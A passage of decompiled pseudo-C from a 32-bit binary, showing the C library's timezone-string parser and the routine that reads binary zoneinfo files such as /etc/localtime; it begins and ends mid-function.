        DAT_0813aab4 = (uint)(cVar9 == '-') * 2 + -1;
      }
      else {
        if (9 < (int)cVar9 - 0x30U) goto LAB_080de3ef;
        DAT_0813aab4 = -1;
      }
      *(ushort **)(&stack0xffffff90 + iVar4) = &local_16;
      *(undefined4 **)(&stack0xffffff8c + iVar4) = &local_14;
      *(int *)((int)&pcStack_78 + iVar4) = (int)&local_14 + 2;
      *(undefined **)((int)aiStack_88 + iVar4 + 0xc) = &DAT_08117ed2;
      *(char **)((int)aiStack_88 + iVar4 + 8) = pcVar3;
      *(undefined4 *)((int)aiStack_88 + iVar4 + 4) = 0x80de640;
      iVar5 = sscanf(*(char **)((int)aiStack_88 + iVar4 + 8),
                     *(char **)((int)aiStack_88 + iVar4 + 0xc));
      if (iVar5 == 2) {
LAB_080de673:
        local_16 = 0;
      }
      else if (iVar5 != 3) {
        if (iVar5 != 1) {
          DAT_0813aab4 = 0;
          goto LAB_080de3ef;
        }
        local_14 = local_14 & 0xffff0000;
        goto LAB_080de673;
      }
      if (local_16 < 0x3b) {
        uVar7 = (uint)local_16;
      }
      else {
        uVar7 = 0x3b;
      }
      if ((ushort)local_14 < 0x3b) {
        iVar5 = (local_14 & 0xffff) * 0x3c;
      }
      else {
        iVar5 = 0xdd4;
      }
      if (local_14._2_2_ < 0x18) {
        iVar10 = (uint)local_14._2_2_ * 0xe10;
      }
      else {
        iVar10 = 0x15180;
      }
      DAT_0813aab4 = DAT_0813aab4 * (iVar10 + uVar7 + iVar5);
      uVar7 = 0;
      cVar9 = *pcVar3;
      do {
        while ((int)cVar9 - 0x30U < 10) {
          pcVar3 = pcVar3 + 1;
          cVar9 = *pcVar3;
        }
        if ((uVar7 < 2) && (cVar9 == ':')) {
          pcVar3 = pcVar3 + 1;
          cVar9 = *pcVar3;
        }
        uVar7 = uVar7 + 1;
      } while (uVar7 < 3);
      if (cVar9 == '\0') {
        DAT_0813aac0 = tz_rules;
        DAT_0813aad4 = DAT_0813aab4;
        goto LAB_080de3ef;
      }
      uVar7 = 0xffffffff;
      pcVar12 = local_48;
      do {
        if (uVar7 == 0) break;
        uVar7 = uVar7 - 1;
        cVar9 = *pcVar12;
        pcVar12 = pcVar12 + 1;
      } while (cVar9 != '\0');
      local_30 = local_48 + ~uVar7;
      *(char **)(&stack0xffffff90 + iVar4) = local_48 + ~uVar7;
      *(char **)(&stack0xffffff8c + iVar4) = "%[^0-9,+-]";
      *(char **)((int)&pcStack_78 + iVar4) = pcVar3;
      *(undefined4 *)((int)aiStack_88 + iVar4 + 0xc) = 0x80de784;
      iVar5 = sscanf(*(char **)((int)&pcStack_78 + iVar4),*(char **)(&stack0xffffff8c + iVar4));
      if (iVar5 == 1) {
        uVar7 = 0xffffffff;
        pcVar12 = local_30;
        do {
          if (uVar7 == 0) break;
          uVar7 = uVar7 - 1;
          cVar9 = *pcVar12;
          pcVar12 = pcVar12 + 1;
        } while (cVar9 != '\0');
        local_24 = ~uVar7 - 1;
        if (2 < ~uVar7 - 1) {
          uVar7 = 0xffffffff;
          pcVar12 = local_30;
          do {
            if (uVar7 == 0) break;
            uVar7 = uVar7 - 1;
            cVar9 = *pcVar12;
            pcVar12 = pcVar12 + 1;
          } while (cVar9 != '\0');
          local_28 = ~uVar7 - 1;
          puVar6 = tzstring_list;
          puVar11 = tzstring_list;
          while (puVar1 = puVar6, puVar1 != (undefined4 *)0x0) {
            if (local_28 <= (uint)puVar1[1]) {
              local_2c = (char *)((int)puVar1 + (puVar1[1] - local_28) + 8);
              *(char **)(&stack0xffffff90 + iVar4) = local_2c;
              *(char **)(&stack0xffffff8c + iVar4) = local_30;
              *(undefined4 *)((int)&pcStack_78 + iVar4) = 0x80dea16;
              iVar5 = strcmp(*(char **)(&stack0xffffff8c + iVar4),
                             *(char **)(&stack0xffffff90 + iVar4));
              puVar6 = tzstring_list;
              if (iVar5 == 0) goto LAB_080dea20;
            }
            puVar11 = puVar1;
            puVar6 = (undefined4 *)*puVar1;
          }
          *(uint *)(&stack0xffffff90 + iVar4) = local_28 + 9;
          *(undefined4 *)(&stack0xffffff8c + iVar4) = 0x80deb17;
          puVar6 = (undefined4 *)malloc(*(size_t *)(&stack0xffffff90 + iVar4));
          if (puVar6 == (undefined4 *)0x0) {
            local_2c = (char *)0x0;
            puVar6 = tzstring_list;
          }
          else {
            *puVar6 = 0;
            puVar6[1] = local_28;
            local_2c = (char *)(puVar6 + 2);
            *(char **)(&stack0xffffff90 + iVar4) = local_30;
            *(undefined4 **)(&stack0xffffff8c + iVar4) = puVar6 + 2;
            *(undefined4 *)((int)&pcStack_78 + iVar4) = 0x80deb39;
            strcpy(*(char **)(&stack0xffffff8c + iVar4),*(char **)(&stack0xffffff90 + iVar4));
            if (puVar11 != (undefined4 *)0x0) {
              *puVar11 = puVar6;
              puVar6 = tzstring_list;
            }
          }
LAB_080dea20:
          tzstring_list = puVar6;
          DAT_0813aac0 = local_2c;
          pcVar3 = pcVar3 + local_24;
          cVar9 = *pcVar3;
          if ((cVar9 == '-') || (cVar9 == '+')) {
            pcVar3 = pcVar3 + 1;
            DAT_0813aad4 = (uint)(cVar9 == '-') * 2 + -1;
          }
          else {
            DAT_0813aad4 = -1;
          }
          *(ushort **)(&stack0xffffff90 + iVar4) = &local_16;
          *(undefined4 **)(&stack0xffffff8c + iVar4) = &local_14;
          *(int *)((int)&pcStack_78 + iVar4) = (int)&local_14 + 2;
          *(undefined **)((int)aiStack_88 + iVar4 + 0xc) = &DAT_08117ed2;
          *(char **)((int)aiStack_88 + iVar4 + 8) = pcVar3;
          *(undefined4 *)((int)aiStack_88 + iVar4 + 4) = 0x80dea5f;
          iVar5 = sscanf(*(char **)((int)aiStack_88 + iVar4 + 8),
                         *(char **)((int)aiStack_88 + iVar4 + 0xc));
          if (iVar5 == 2) {
LAB_080deb7c:
            local_16 = 0;
LAB_080deb82:
            if (local_16 < 0x3b) {
              uVar7 = (uint)local_16;
            }
            else {
              uVar7 = 0x3b;
            }
            if ((ushort)local_14 < 0x3b) {
              iVar5 = (local_14 & 0xffff) * 0x3c;
            }
            else {
              iVar5 = 0xdd4;
            }
            if (local_14._2_2_ < 0x17) {
              iVar10 = (uint)local_14._2_2_ * 0xe10;
            }
            else {
              iVar10 = 0x14370;
            }
            DAT_0813aad4 = DAT_0813aad4 * (iVar10 + uVar7 + iVar5);
          }
          else {
            if (iVar5 == 3) goto LAB_080deb82;
            if (iVar5 == 1) {
              local_14 = local_14 & 0xffff0000;
              goto LAB_080deb7c;
            }
            DAT_0813aad4 = DAT_0813aab4 + 0xe10;
          }
          uVar7 = 0;
          cVar9 = *pcVar3;
          do {
            while ((int)cVar9 - 0x30U < 10) {
              pcVar3 = pcVar3 + 1;
              cVar9 = *pcVar3;
            }
            if ((uVar7 < 2) && (cVar9 == ':')) {
              pcVar3 = pcVar3 + 1;
              cVar9 = *pcVar3;
            }
            uVar7 = uVar7 + 1;
          } while (uVar7 < 3);
          if ((cVar9 != '\0') && ((cVar9 != ',' || (pcVar3[1] != '\0')))) goto LAB_080de790;
          *(int *)(&stack0xffffff90 + iVar4) = DAT_0813aad4;
          *(int *)(&stack0xffffff8c + iVar4) = DAT_0813aab4;
          *(char **)((int)&pcStack_78 + iVar4) = DAT_0813aac0;
          *(char **)((int)aiStack_88 + iVar4 + 0xc) = tz_rules;
          *(undefined4 *)((int)aiStack_88 + iVar4 + 8) = 0x80deae0;
          __tzfile_default();
          if (__use_tzfile != 0) {
            *(char **)(&stack0xffffff90 + iVar4) = old_tz;
            *(undefined4 *)(&stack0xffffff8c + iVar4) = 0x80deafb;
            free(*(void **)(&stack0xffffff90 + iVar4));
            old_tz = (char *)0x0;
            return *(uint *)(&stack0xffffff90 + iVar4);
          }
        }
      }
      cVar9 = *pcVar3;
LAB_080de790:
      puVar11 = &DAT_0813aabc;
      puVar6 = &tz_rules;
      do {
        pcVar3 = pcVar3 + (cVar9 == ',');
        cVar9 = *pcVar3;
        if ((cVar9 == 'J') || ((int)cVar9 - 0x30U < 10)) {
          puVar11[-6] = (uint)(cVar9 == 'J');
          if (((cVar9 == 'J') == 1) && (pcVar3 = pcVar3 + 1, 9 < (int)*pcVar3 - 0x30U))
          goto LAB_080de3ef;
          *(undefined4 *)(&stack0xffffff90 + iVar4) = 0;
          *(undefined4 *)(&stack0xffffff8c + iVar4) = 10;
          *(char ***)((int)&pcStack_78 + iVar4) = &local_1c;
          *(char **)((int)aiStack_88 + iVar4 + 0xc) = pcVar3;
          *(undefined4 *)((int)aiStack_88 + iVar4 + 8) = 0x80de7e6;
          uVar2 = __strtoul_internal();
          *(ushort *)(puVar11 + -4) = uVar2;
          if (((pcVar3 == local_1c) || (0x16d < uVar2)) ||
             ((pcVar3 = local_1c, puVar11[-6] == 1 && (uVar2 == 0)))) goto LAB_080de3ef;
        }
        else if (cVar9 == 'M') {
          puVar11[-6] = 2;
          *(int **)(&stack0xffffff90 + iVar4) = &local_20;
          *(undefined4 **)(&stack0xffffff8c + iVar4) = puVar6 + 3;
          *(int *)((int)&pcStack_78 + iVar4) = (int)puVar6 + 10;
          *(undefined4 **)((int)aiStack_88 + iVar4 + 0xc) = puVar6 + 2;
          *(char **)((int)aiStack_88 + iVar4 + 8) = "M%hu.%hu.%hu%n";
          *(char **)((int)aiStack_88 + iVar4 + 4) = pcVar3;
          *(undefined4 *)((int)aiStack_88 + iVar4) = 0x80de911;
          iVar5 = sscanf(*(char **)((int)aiStack_88 + iVar4 + 4),
                         *(char **)((int)aiStack_88 + iVar4 + 8));
          if (((((iVar5 != 3) || (*(ushort *)(puVar11 + -5) == 0)) ||
               (0xc < *(ushort *)(puVar11 + -5))) ||
              ((*(ushort *)((int)puVar11 + -0x12) == 0 || (5 < *(ushort *)((int)puVar11 + -0x12)))))
             || (6 < *(ushort *)(puVar11 + -4))) goto LAB_080de3ef;
          pcVar3 = pcVar3 + local_20;
        }
        else {
          if (cVar9 != '\0') goto LAB_080de3ef;
          puVar11[-6] = 2;
          if ((char **)puVar6 == &tz_rules) {
            _DAT_0813aaa8 = 4;
            _DAT_0813aaaa = 1;
            DAT_0813aaac = 0;
          }
          else {
            *(undefined2 *)(puVar11 + -5) = 10;
            *(undefined2 *)((int)puVar11 + -0x12) = 5;
            *(undefined2 *)(puVar11 + -4) = 0;
          }
        }
        cVar9 = *pcVar3;
        if (cVar9 == '\0') {
LAB_080de827:
          puVar11[-3] = 0x1c20;
        }
        else {
          if (cVar9 != '/') {
            if (cVar9 == ',') goto LAB_080de827;
            goto LAB_080de3ef;
          }
          pcVar3 = pcVar3 + 1;
          if (*pcVar3 == '\0') goto LAB_080de3ef;
          *(ushort **)(&stack0xffffff90 + iVar4) = &local_16;
          *(undefined4 **)(&stack0xffffff8c + iVar4) = &local_14;
          *(int *)((int)&pcStack_78 + iVar4) = (int)&local_14 + 2;
          *(undefined **)((int)aiStack_88 + iVar4 + 0xc) = &DAT_08117ed2;
          *(char **)((int)aiStack_88 + iVar4 + 8) = pcVar3;
          *(undefined4 *)((int)aiStack_88 + iVar4 + 4) = 0x80de98d;
          iVar5 = sscanf(*(char **)((int)aiStack_88 + iVar4 + 8),
                         *(char **)((int)aiStack_88 + iVar4 + 0xc));
          if (iVar5 == 2) {
LAB_080de9a9:
            local_16 = 0;
          }
          else if (iVar5 != 3) {
            if (iVar5 != 1) {
              local_14 = 0x20000;
            }
            local_14 = local_14 & 0xffff0000;
            goto LAB_080de9a9;
          }
          uVar7 = 0;
          do {
            for (; (int)*pcVar3 - 0x30U < 10; pcVar3 = pcVar3 + 1) {
            }
            if ((uVar7 < 2) && (*pcVar3 == ':')) {
              pcVar3 = pcVar3 + 1;
            }
            uVar7 = uVar7 + 1;
          } while (uVar7 < 3);
          puVar11[-3] = (local_14 >> 0x10) * 0xe10 + (local_14 & 0xffff) * 0x3c + (uint)local_16;
        }
        *puVar11 = 0xffffffff;
        puVar11 = puVar11 + 8;
        puVar6 = puVar6 + 8;
        if (puVar11 == &types) goto LAB_080de3ef;
        cVar9 = *pcVar3;
      } while( true );
    }
  }
  DAT_0813aac0 = "UTC";
  tz_rules = "UTC";
  DAT_0813aac4 = 0;
  DAT_0813aaa4 = 0;
  DAT_0813aaac = 0;
  _DAT_0813aaaa = 0;
  _DAT_0813aaa8 = 0;
  DAT_0813aacc = 0;
  DAT_0813aaca = 0;
  DAT_0813aac8 = 0;
  DAT_0813aad0 = 0;
  DAT_0813aab0 = 0;
  DAT_0813aad4 = 0;
  DAT_0813aab4 = 0;
  DAT_0813aad8 = 0xffffffff;
  DAT_0813aab8 = 0xffffffff;
  DAT_0813aadc = 0;
  DAT_0813aabc = 0;
LAB_080de3ef:
  uVar7 = 0xffffffff;
  pcVar3 = tz_rules;
  do {
    if (uVar7 == 0) break;
    uVar7 = uVar7 - 1;
    cVar9 = *pcVar3;
    pcVar3 = pcVar3 + 1;
  } while (cVar9 != '\0');
  uVar8 = 0xffffffff;
  pcVar3 = DAT_0813aac0;
  do {
    if (uVar8 == 0) break;
    uVar8 = uVar8 - 1;
    cVar9 = *pcVar3;
    pcVar3 = pcVar3 + 1;
  } while (cVar9 != '\0');
  if (__tzname_cur_max < ~uVar7 - 1) {
    __tzname_cur_max = ~uVar7 - 1;
  }
  uVar7 = __tzname_cur_max;
  if (__tzname_cur_max < ~uVar8 - 1) {
    __tzname_cur_max = ~uVar8 - 1;
  }
  tzname = tz_rules;
  PTR_DAT_08132b1c = DAT_0813aac0;
  timezone = -DAT_0813aab4;
  daylight = (uint)(DAT_0813aab4 != DAT_0813aad4);
  return uVar7;
}

// ---- __tzfile_read @ 080df198 ----
uint __tzfile_read(char *param_1,int param_2,int *param_3)

{
  byte *pbVar1;
  bool bVar2;
  ushort uVar3;
  char *pcVar4;
  undefined1 *puVar5;
  FILE *pFVar6;
  size_t sVar7;
  void *pvVar8;
  ushort uVar12;
  int *piVar9;
  int *piVar10;
  undefined *puVar11;
  uint uVar13;
  undefined4 *puVar14;
  int iVar15;
  undefined4 *puVar16;
  char cVar17;
  int iVar18;
  int *piVar19;
  uint uVar20;
  char *pcVar21;
  bool bVar22;
  uint auStackY_f0 [5];
  int local_d4;
  int local_d0;
  int local_cc;
  undefined4 local_c8;
  size_t local_c4;
  uint local_c0;
  uint local_bc;
  int local_b8;
  uint local_b4;
  uint local_b0;
  int local_ac;
  int local_a8;
  int local_a4;
  int local_a0;
  int local_9c;
  uint local_58;
  int local_48;
  int local_44;
  undefined1 local_40 [44];
  undefined1 local_14 [4];
  
  local_c8 = __use_tzfile;
  __use_tzfile = 0;
  if (param_1 == (char *)0x0) {
    param_1 = "/etc/localtime";
    cVar17 = s__etc_localtime_08117eaa[0];
  }
  else {
    cVar17 = *param_1;
    piVar9 = &local_d4;
    if (cVar17 == '\0') goto LAB_080df1cd;
    if (__libc_enable_secure != 0) {
      bVar22 = cVar17 == '/';
      if (bVar22) {
        iVar15 = 0xf;
        pcVar4 = param_1;
        pcVar21 = "/etc/localtime";
        do {
          if (iVar15 == 0) break;
          iVar15 = iVar15 + -1;
          bVar22 = *pcVar4 == *pcVar21;
          pcVar4 = pcVar4 + 1;
          pcVar21 = pcVar21 + 1;
        } while (bVar22);
        if (!bVar22) {
          iVar15 = 0x13;
          pcVar4 = param_1;
          pcVar21 = "/usr/share/zoneinfo";
          do {
            if (iVar15 == 0) break;
            iVar15 = iVar15 + -1;
            bVar22 = *pcVar4 == *pcVar21;
            pcVar4 = pcVar4 + 1;
            pcVar21 = pcVar21 + 1;
          } while (bVar22);
          piVar9 = &local_d4;
          if (!bVar22) goto LAB_080df1cd;
        }
      }
      auStackY_f0[4] = 0x80df20b;
      pcVar4 = strstr(param_1,"../");
      piVar9 = &local_d4;
      if (pcVar4 != (char *)0x0) goto LAB_080df1cd;
    }
  }
  piVar19 = &local_d4;
  if (cVar17 != '/') {
    pcVar4 = getenv("TZDIR");
    if ((pcVar4 == (char *)0x0) || (*pcVar4 == '\0')) {
      pcVar4 = "/usr/share/zoneinfo";
      iVar15 = 0x13;
    }
    else {
      uVar13 = 0xffffffff;
      pcVar21 = pcVar4;
      do {
        if (uVar13 == 0) break;
        uVar13 = uVar13 - 1;
        cVar17 = *pcVar21;
        pcVar21 = pcVar21 + 1;
      } while (cVar17 != '\0');
      iVar15 = ~uVar13 - 1;
    }
    uVar13 = 0xffffffff;
    pcVar21 = param_1;
    do {
      if (uVar13 == 0) break;
      uVar13 = uVar13 - 1;
      cVar17 = *pcVar21;
      pcVar21 = pcVar21 + 1;
    } while (cVar17 != '\0');
    iVar18 = -(iVar15 + 0x13 + ~uVar13 & 0xfffffffc);
    pcVar21 = (char *)((int)&local_c8 + iVar18 + 3 & 0xfffffff0);
    *(int *)(&stack0xffffff28 + iVar18) = iVar15;
    *(char **)(&stack0xffffff24 + iVar18) = pcVar4;
    *(char **)((int)auStackY_f0 + iVar18 + 0x10) = pcVar21;
    *(undefined4 *)((int)auStackY_f0 + iVar18 + 0xc) = 0x80df266;
    puVar5 = (undefined1 *)
             mempcpy(*(void **)((int)auStackY_f0 + iVar18 + 0x10),
                     *(void **)(&stack0xffffff24 + iVar18),*(size_t *)(&stack0xffffff28 + iVar18));
    *puVar5 = 0x2f;
    *(uint *)((int)auStackY_f0 + iVar18 + 0xc) = ~uVar13;
    *(char **)((int)auStackY_f0 + iVar18 + 8) = param_1;
    *(undefined1 **)((int)auStackY_f0 + iVar18 + 4) = puVar5 + 1;
    *(undefined4 *)((int)auStackY_f0 + iVar18) = 0x80df274;
    memcpy(*(void **)((int)auStackY_f0 + iVar18 + 4),*(void **)((int)auStackY_f0 + iVar18 + 8),
           *(size_t *)((int)auStackY_f0 + iVar18 + 0xc));
    piVar19 = (int *)((int)&local_d4 + iVar18);
    param_1 = pcVar21;
  }
  if (local_c8 != 0) {
    *(int **)((int)piVar19 + -4) = &local_a0;
    *(char **)((int)piVar19 + -8) = param_1;
    *(undefined4 *)((int)piVar19 + -0xc) = 3;
    *(undefined4 *)((int)piVar19 + -0x10) = 0x80df295;
    iVar15 = __xstat64(*(int *)((int)piVar19 + -0xc),*(char **)((int)piVar19 + -8),
                       *(stat64 **)((int)piVar19 + -4));
    if ((((iVar15 == 0) && (local_44 == DAT_0813ab14 && tzfile_ino == local_48)) &&
        (local_9c == DAT_0813ab1c && tzfile_dev == local_a0)) && (local_58 == tzfile_mtime)) {
      __use_tzfile = 1;
      return tzfile_mtime;
    }
  }
  *(undefined **)((int)piVar19 + -4) = &DAT_08109c52;
  *(char **)((int)piVar19 + -8) = param_1;
  *(undefined4 *)((int)piVar19 + -0xc) = 0x80df2ad;
  pFVar6 = fopen(*(char **)((int)piVar19 + -8),*(char **)((int)piVar19 + -4));
  piVar9 = piVar19;
  if (pFVar6 != (FILE *)0x0) {
    *(FILE **)((int)piVar19 + -4) = pFVar6;
    *(undefined4 *)((int)piVar19 + -8) = 0x80df2bf;
    iVar15 = fileno(*(FILE **)((int)piVar19 + -4));
    *(int **)((int)piVar19 + -8) = &local_a0;
    *(int *)((int)piVar19 + -0xc) = iVar15;
    *(undefined4 *)((int)piVar19 + -0x10) = 3;
    *(undefined4 *)((int)piVar19 + -0x14) = 0x80df2ce;
    iVar15 = __fxstat64(*(int *)((int)piVar19 + -0x10),*(int *)((int)piVar19 + -0xc),
                        *(stat64 **)((int)piVar19 + -8));
    if (iVar15 == 0) {
      *(void **)((int)piVar19 + -4) = transitions;
      *(undefined4 *)((int)piVar19 + -8) = 0x80df2e4;
      free(*(void **)((int)piVar19 + -4));
      transitions = (void *)0x0;
      tzfile_dev = local_a0;
      DAT_0813ab1c = local_9c;
      tzfile_ino = local_48;
      DAT_0813ab14 = local_44;
      tzfile_mtime = local_58;
      *(undefined4 *)((int)piVar19 + -8) = 2;
      *(FILE **)((int)piVar19 + -0xc) = pFVar6;
      *(undefined4 *)((int)piVar19 + -0x10) = 0x80df326;
      __fsetlocking();
      *(FILE **)((int)piVar19 + -0x10) = pFVar6;
      *(undefined4 *)((int)piVar19 + -0x14) = 1;
      *(undefined4 *)((int)piVar19 + -0x18) = 0x2c;
      *(undefined1 **)((int)piVar19 + -0x1c) = local_40;
      *(undefined4 *)((int)piVar19 + -0x20) = 0x80df334;
      sVar7 = fread_unlocked(*(void **)((int)piVar19 + -0x1c),*(size_t *)((int)piVar19 + -0x18),
                             *(size_t *)((int)piVar19 + -0x14),*(FILE **)((int)piVar19 + -0x10));
      if (sVar7 == 1) {
        num_transitions =
             CONCAT22((ushort)local_40._32_4_ >> 8 | (ushort)local_40._32_4_ << 8,
                      SUB42(local_40._32_4_,2) >> 8 | SUB42(local_40._32_4_,2) << 8);
        num_types = CONCAT22((ushort)local_40._36_4_ >> 8 | (ushort)local_40._36_4_ << 8,
                             SUB42(local_40._36_4_,2) >> 8 | SUB42(local_40._36_4_,2) << 8);
        local_c4 = CONCAT22((ushort)local_40._40_4_ >> 8 | (ushort)local_40._40_4_ << 8,
                            SUB42(local_40._40_4_,2) >> 8 | SUB42(local_40._40_4_,2) << 8);
        num_leaps = CONCAT22((ushort)local_40._28_4_ >> 8 | (ushort)local_40._28_4_ << 8,
                             SUB42(local_40._28_4_,2) >> 8 | SUB42(local_40._28_4_,2) << 8);
        local_c0 = CONCAT22((ushort)local_40._24_4_ >> 8 | (ushort)local_40._24_4_ << 8,
                            SUB42(local_40._24_4_,2) >> 8 | SUB42(local_40._24_4_,2) << 8);
        local_bc = CONCAT22((ushort)local_40._20_4_ >> 8 | (ushort)local_40._20_4_ << 8,
                            SUB42(local_40._20_4_,2) >> 8 | SUB42(local_40._20_4_,2) << 8);
        uVar13 = num_transitions * 5 + 3U & 0xfffffffc;
        uVar20 = uVar13 + 3 + local_c4 + num_types * 8 & 0xfffffffc;
        *(uint *)((int)piVar19 + -4) = uVar20 + num_leaps * 8 + param_2;
        *(undefined4 *)((int)piVar19 + -8) = 0x80df3ea;
        pvVar8 = malloc(*(size_t *)((int)piVar19 + -4));
        transitions = pvVar8;
        if (pvVar8 != (void *)0x0) {
          local_d0 = num_transitions;
          local_d4 = num_transitions * 4;
          type_idxs = (void *)(num_transitions * 4 + (int)pvVar8);
          types = (int *)((int)pvVar8 + uVar13);
          zone_names = types + num_types * 2;
          leaps = (int)pvVar8 + uVar20;
          if (param_2 != 0) {
            *param_3 = leaps + num_leaps * 8;
          }
          *(FILE **)((int)piVar19 + -4) = pFVar6;
          *(int *)((int)piVar19 + -8) = local_d4 + local_d0;
          *(undefined4 *)((int)piVar19 + -0xc) = 1;
          *(void **)((int)piVar19 + -0x10) = pvVar8;
          *(undefined4 *)((int)piVar19 + -0x14) = 0x80df45e;
          sVar7 = fread_unlocked(*(void **)((int)piVar19 + -0x10),*(size_t *)((int)piVar19 + -0xc),
                                 *(size_t *)((int)piVar19 + -8),*(FILE **)((int)piVar19 + -4));
          iVar15 = num_transitions;
          uVar13 = num_types;
          local_ac = num_transitions;
          if (num_transitions * 5 == sVar7) {
            if (num_transitions != 0) {
              iVar18 = 0;
              do {
                if (num_types <= *(byte *)(iVar18 + (int)type_idxs)) goto LAB_080df777;
                iVar18 = iVar18 + 1;
              } while (num_transitions != iVar18);
            }
            if (num_transitions + -1 != -1) {
              puVar14 = (undefined4 *)((num_transitions + -1) * 4 + (int)transitions);
              iVar18 = 0;
              puVar16 = puVar14;
              do {
                uVar3 = (ushort)*puVar14;
                uVar12 = (ushort)((uint)*puVar14 >> 0x10);
                *puVar16 = CONCAT22(uVar3 >> 8 | uVar3 << 8,uVar12 >> 8 | uVar12 << 8);
                iVar18 = iVar18 + 1;
                puVar14 = puVar14 + -1;
                puVar16 = puVar16 + -1;
              } while (iVar15 != iVar18);
            }
            if (uVar13 != 0) {
              local_b4 = 0;
              do {
                puVar5 = local_14;
                iVar15 = 4;
                do {
                  pbVar1 = (byte *)pFVar6->_IO_read_ptr;
                  if (pbVar1 < pFVar6->_IO_read_end) {
                    uVar13 = (uint)*pbVar1;
                    pFVar6->_IO_read_ptr = (char *)(pbVar1 + 1);
                  }
                  else {
                    *(FILE **)((int)piVar19 + -4) = pFVar6;
                    *(undefined4 *)((int)piVar19 + -8) = 0x80dfa59;
                    uVar13 = __uflow(*(_IO_FILE **)((int)piVar19 + -4));
                  }
                  if (uVar13 == 0xffffffff) break;
                  *puVar5 = (char)uVar13;
                  puVar5 = puVar5 + 1;
                  iVar15 = iVar15 + -1;
                } while (iVar15 != 0);
                if (iVar15 != 0) goto LAB_080df777;
                pbVar1 = (byte *)pFVar6->_IO_read_ptr;
                if (pbVar1 < pFVar6->_IO_read_end) {
                  uVar13 = (uint)*pbVar1;
                  pFVar6->_IO_read_ptr = (char *)(pbVar1 + 1);
                }
                else {
                  *(FILE **)((int)piVar19 + -4) = pFVar6;
                  *(undefined4 *)((int)piVar19 + -8) = 0x80dfaf2;
                  uVar13 = __uflow(*(_IO_FILE **)((int)piVar19 + -4));
                }
                uVar20 = local_b4;
                if (1 < uVar13) goto LAB_080df777;
                *(char *)(types + local_b4 * 2 + 1) = (char)uVar13;
                pbVar1 = (byte *)pFVar6->_IO_read_ptr;
                if (pbVar1 < pFVar6->_IO_read_end) {
                  uVar13 = (uint)*pbVar1;
                  pFVar6->_IO_read_ptr = (char *)(pbVar1 + 1);
                }
                else {
                  *(FILE **)((int)piVar19 + -4) = pFVar6;
                  *(undefined4 *)((int)piVar19 + -8) = 0x80dfb07;
                  uVar13 = __uflow(*(_IO_FILE **)((int)piVar19 + -4));
                }
                if (local_c4 < uVar13) goto LAB_080df777;
                piVar10 = types + uVar20 * 2;
                *(char *)((int)piVar10 + 5) = (char)uVar13;
                *piVar10 = CONCAT22(local_14._0_2_ >> 8 | local_14._0_2_ << 8,
                                    local_14._2_2_ >> 8 | local_14._2_2_ << 8);
                local_b4 = local_b4 + 1;
              } while (local_b4 < num_types);
            }
            *(FILE **)((int)piVar19 + -4) = pFVar6;
            *(size_t *)((int)piVar19 + -8) = local_c4;
            *(undefined4 *)((int)piVar19 + -0xc) = 1;
            *(int **)((int)piVar19 + -0x10) = zone_names;
            *(undefined4 *)((int)piVar19 + -0x14) = 0x80df59e;
            sVar7 = fread_unlocked(*(void **)((int)piVar19 + -0x10),*(size_t *)((int)piVar19 + -0xc)
                                   ,*(size_t *)((int)piVar19 + -8),*(FILE **)((int)piVar19 + -4));
            if (local_c4 == sVar7) {
              if (num_leaps != 0) {
                local_b0 = 0;
                do {
                  puVar5 = local_14;
                  iVar15 = 4;
                  do {
                    pbVar1 = (byte *)pFVar6->_IO_read_ptr;
                    if (pbVar1 < pFVar6->_IO_read_end) {
                      uVar13 = (uint)*pbVar1;
                      pFVar6->_IO_read_ptr = (char *)(pbVar1 + 1);
                    }
                    else {
                      *(FILE **)((int)piVar19 + -4) = pFVar6;
                      *(undefined4 *)((int)piVar19 + -8) = 0x80dfa84;
                      uVar13 = __uflow(*(_IO_FILE **)((int)piVar19 + -4));
                    }
                    if (uVar13 == 0xffffffff) break;
                    *puVar5 = (char)uVar13;
                    puVar5 = puVar5 + 1;
                    iVar15 = iVar15 + -1;
                  } while (iVar15 != 0);
                  if (iVar15 != 0) goto LAB_080df777;
                  local_cc = local_b0 * 8;
                  *(uint *)(leaps + local_b0 * 8) =
                       CONCAT22(local_14._0_2_ >> 8 | local_14._0_2_ << 8,
                                local_14._2_2_ >> 8 | local_14._2_2_ << 8);
                  puVar5 = local_14;
                  iVar15 = 4;
                  do {
                    pbVar1 = (byte *)pFVar6->_IO_read_ptr;
                    if (pbVar1 < pFVar6->_IO_read_end) {
                      uVar13 = (uint)*pbVar1;
                      pFVar6->_IO_read_ptr = (char *)(pbVar1 + 1);
                    }
                    else {
                      *(FILE **)((int)piVar19 + -4) = pFVar6;
                      *(undefined4 *)((int)piVar19 + -8) = 0x80dfa76;
                      uVar13 = __uflow(*(_IO_FILE **)((int)piVar19 + -4));
                    }
                    if (uVar13 == 0xffffffff) break;
                    *puVar5 = (char)uVar13;
                    puVar5 = puVar5 + 1;
                    iVar15 = iVar15 + -1;
                  } while (iVar15 != 0);
                  if (iVar15 != 0) goto LAB_080df777;
                  *(uint *)(leaps + 4 + local_cc) =
                       CONCAT22(local_14._0_2_ >> 8 | local_14._0_2_ << 8,
                                local_14._2_2_ >> 8 | local_14._2_2_ << 8);
                  local_b0 = local_b0 + 1;
                } while (local_b0 < num_leaps);
              }
              if (local_c0 == 0) {
                uVar13 = 0;
              }
              else {
                uVar13 = 0;
                do {
                  pbVar1 = (byte *)pFVar6->_IO_read_ptr;
                  if (pbVar1 < pFVar6->_IO_read_end) {
                    uVar20 = (uint)*pbVar1;
                    pFVar6->_IO_read_ptr = (char *)(pbVar1 + 1);
                  }
                  else {
                    *(FILE **)((int)piVar19 + -4) = pFVar6;
                    *(undefined4 *)((int)piVar19 + -8) = 0x80df9e7;
                    uVar20 = __uflow(*(_IO_FILE **)((int)piVar19 + -4));
                  }
                  if (uVar20 == 0xffffffff) goto LAB_080df777;
                  *(bool *)((int)types + uVar13 * 8 + 6) = uVar20 != 0;
                  uVar13 = uVar13 + 1;
                } while (uVar13 < local_c0);
              }
              if (uVar13 < num_types) {
                piVar10 = types + uVar13 * 2;
                iVar18 = 0;
                iVar15 = num_types - uVar13;
                do {
                  *(undefined1 *)((int)piVar10 + 6) = 0;
                  iVar18 = iVar18 + 1;
                  piVar10 = piVar10 + 2;
                } while (iVar15 != iVar18);
              }
              if (local_bc == 0) {
                uVar13 = 0;
              }
              else {
                uVar13 = 0;
                do {
                  pbVar1 = (byte *)pFVar6->_IO_read_ptr;
                  if (pbVar1 < pFVar6->_IO_read_end) {
                    uVar20 = (uint)*pbVar1;
                    pFVar6->_IO_read_ptr = (char *)(pbVar1 + 1);
                  }
                  else {
                    *(FILE **)((int)piVar19 + -4) = pFVar6;
